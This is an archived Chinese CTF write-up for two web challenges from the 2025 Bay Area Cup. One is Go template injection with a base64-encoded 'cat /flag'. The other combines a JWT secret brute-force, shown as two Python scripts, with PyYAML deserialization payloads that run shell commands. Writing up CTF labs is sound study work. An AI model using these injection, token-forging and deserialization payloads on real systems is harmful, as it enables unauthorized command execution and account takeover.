---
title: 2025年湾区杯网络安全大赛web题解
author: symv1a,symv1a@163.com
blog_name: symv1a
blog_url: https://symya.github.io/
source_url: https://symya.github.io/post/bay-area-cup-ziewoh.html
published_at: '2025-09-08'
archived_at: '2027-01-01'
category: 10-ctf-writeups
tags:
- CTF
summary: '2025年湾区杯网络安全大赛web题解Websstigo 模版引擎注入 存在两个函数可用 exec​ B64Decode 执行 {{ exec (B64Decode "Y2F0IC9mbGFn") }}即可得到flag: ez_pythonjwt伪造，获得执行权限
  随便写一点，然后得到报错中的hint 1{"error...'
license: 版权归原作者所有
content_hash: sha256:b1d5af0bd5de549b64e480feefe9708fbfcbf9e897e36e47aac836e373223a7c
---

> **原文标题**：2025年湾区杯网络安全大赛web题解
> **作者 / 博客**：symv1a,symv1a@163.com（[symv1a](https://symya.github.io/)）
> **原文链接**：<https://symya.github.io/post/bay-area-cup-ziewoh.html>
> **发布日期**：2025-09-08 ｜ **归档日期**：2027-01-01
> **版权声明**：本文归档仅用于网络安全技术学习与防原链接失效备份，版权归原作者所有。如原作者不希望被收录，请提交 Issue，我们将第一时间移除。

---

# **Web**

## ssti

go 模版引擎注入

![](./images/01.webp)

![](https://cdn.jsdelivr.net/gh/symya/MyPic@main/2025/20260106143908.jpg)

存在两个函数可用 `exec`​ `B64Decode`

执行 `{{ exec (B64Decode "Y2F0IC9mbGFn") }}`即可得到flag:

![](https://cdn.jsdelivr.net/gh/symya/MyPic@main/2025/20260106143910.png)

## ez_python

jwt伪造，获得执行权限

随便写一点，然后得到报错中的hint

```bash
{"error":"JWT Decode Failed. Key Hint","hint":"Key starts with \"@o70xO$0%#qR9#**\". The 2 missing chars are alphanumeric (letters and numbers)."}
```

得到密钥，爆破两位

```
@o70xO$0%#qR9#**
```

```python
import hmac, hashlib, base64, string

# 已知的 JWT
token = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6Imd1ZXN0Iiwicm9sZSI6InVzZXIifQ.karYCKLm5IhtINWMSZkSe1nYvrhyg5TgsrEm7VR1D0E"

# 已知的密钥前缀（两位未知，用 ** 表示）
prefix = "@o70xO$0%#qR9#"

# 组合 JWT 的前两段（用于 HMAC 输入）
header, payload, sig_b64url = token.split(".")
signing_input = f"{header}.{payload}".encode()

# Base64URL 解码签名（注意补齐 '='）
pad = "=" * (-len(sig_b64url) % 4)
target_sig = base64.urlsafe_b64decode(sig_b64url + pad)

# 备选字符集：字母、数字、常见符号（等同于可打印 ASCII）
charset = string.ascii_letters + string.digits + string.punctuation

def try_bruteforce():
    for a in charset:
        for b in charset:
            key = (prefix + a + b).encode()
            mac = hmac.new(key, signing_input, hashlib.sha256).digest()
            if hmac.compare_digest(mac, target_sig):
                return prefix + a + b
    return None

full_key = try_bruteforce()
print("FOUND KEY:", full_key)
```

​`FOUND KEY: @o70xO$0%#qR9#m0`

```
import jwt
import string
import itertools

# 目标 JWT token
target_token = "eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.eyJ1c2VybmFtZSI6Imd1ZXN0Iiwicm9sZSI6InVzZXIifQ.karYCKLm5IhtINWMSZkSe1nYvrhyg5TgsrEm7VR1D0E"

# 已知密钥前缀
partial_secret = "@o70xO$0%#qR9#"

charset = string.ascii_letters + string.digits

# 已知 payload
payload = {
    "username": "guest",
    "role": "user"
}

# 已知 header
headers = {
    "alg": "HS256",
    "typ": "JWT"
}

def generate_token(secret: str) -> str:
    return jwt.encode(payload, secret, algorithm="HS256", headers=headers)

def brute_force_secret():
    for c1, c2 in itertools.product(charset, repeat=2):
        candidate = partial_secret + c1 + c2
        try:
            token = generate_token(candidate)
            if token == target_token:
                print(f"[✓] 找到密钥: {candidate}")
                return candidate
        except Exception as e:
            continue
    print("[-] 爆破失败，未找到匹配的密钥。")
    return None

if __name__ == "__main__":
    brute_force_secret()
```

@o70xO$0%#qR9#m0

YAML利用Python标签来实现代码执行

```bash
 !!python/object/apply:builtins.eval
- "__import__('os').popen('ls /').read()"
```

{“result”:”app\nbin\nboot\ndev\netc\nf1111ag\nhome\nlib\nlib64\nmedia\nmnt\nopt\nproc\nroot\nrun\nsbin\nsrv\nsys\ntmp\nusr\nvar\n”}

![](./images/02.webp)

```bash
!!python/object/apply:builtins.str
!!python/object/apply:subprocess.check_output
["/bin/sh", "-lc", "id; uname -a; pwd"]
utf-8
```

![](./images/03.webp)

‍
